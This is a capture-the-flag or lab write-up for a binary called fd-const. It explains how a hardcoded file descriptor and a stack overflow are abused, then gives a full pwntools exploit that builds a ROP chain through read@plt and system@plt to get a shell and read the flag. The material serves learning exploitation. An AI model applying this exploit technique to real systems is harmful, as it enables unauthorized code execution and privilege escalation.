## Description
This one was more challenging. The binary has a simple mistake. It opens `/etc/passwd`, and reads it out. The mistake is that the `read()` call actually has a hardcoded fd `3`. so if we set that file descriptor to something else, the binary reads that file onto the stack and prints it. 

Doing `exec 3</proc/flag && /home/lab05/fd-const/target` will not work, because the flag needs to be opened by the owner of the binary for the flag to be valid. 

So we just create a `payload.bin` file which contains enough bytes for the overflow, and then we must carefully overwrite the local variables which are used to null-terminate the buffer without causing a segfault. Once we do this, we can overwrite the return pointer to redirect execution, but where do we redirect it to? We can’t go to libc since that’s randomized, and we don’t have a way of leaking memory. We can however call function that are already in the plt, like `read` and `system`. 

Except, we need to have a pointer to /bin/sh on the stack. Not the actual value of bin/sh, but a pointer to it. This is tricky to get– we can’t use the libc /bin/sh string, and we can't just write /bin/sh. What we can do, is call `read(STDIN, 0x804c02c, 8)`, which allows us to set whatever we want in the .bss section, which is writable and static. Then, we return into `system@plt`, with the argument as the same buffer in .bss, which now contains `/bin/sh` or whatever we want to execute.  

## Exploit

```
#!/usr/bin/env python3

from pwn import * 
import sys

DEBUG = '-d' in sys.argv
BIN = '/home/lab05/fd-const/target'
GDB = '''
init-pwndbg
b *main
b *start
b *start+249
c
'''


BUFFER_START = 0xff916380 #0xffde9f10
bss = 0x804c02c
g_read = 0x8049040
g_system = 0x8049080
def write_payload(): 
    with open('./payload.bin', 'wb') as f: 
        rop = p32(g_read)
        rop += p32(g_system)
        rop += p32(0) # read from stdin
        rop += p32(bss) # bss section is r/w
        rop += p32(16)

        payload = b''
        payload += b'A'*(5908-len(payload))
        payload += (p32(bss)) # overwrite edx with the buffer start 
        payload += (p32(0))#len(payload)+0x14+len(rop))) # ebp - 0x14 
        payload += b'B'*0x10
        payload += rop
        f.write(payload)

def launch(): 
    if DEBUG: 
        return gdb.debug([BIN], env={}, gdbscript=GDB, close_fds=False)
    return process([BIN], env={}, close_fds=False)



write_payload()
payload_file = open('./payload.bin', 'rb')
payload_fd = payload_file.fileno()

print(f"[*] payload opened as fd {payload_fd}")

import os

try:
    os.close(3)
except:
    pass

# Duplicate our flag_fd to fd 3
os.dup2(payload_fd, 3)

print("[*] payload is now fd 3")
p = launch()
p.sendline('cat /proc/flag')
p.interactive()
```
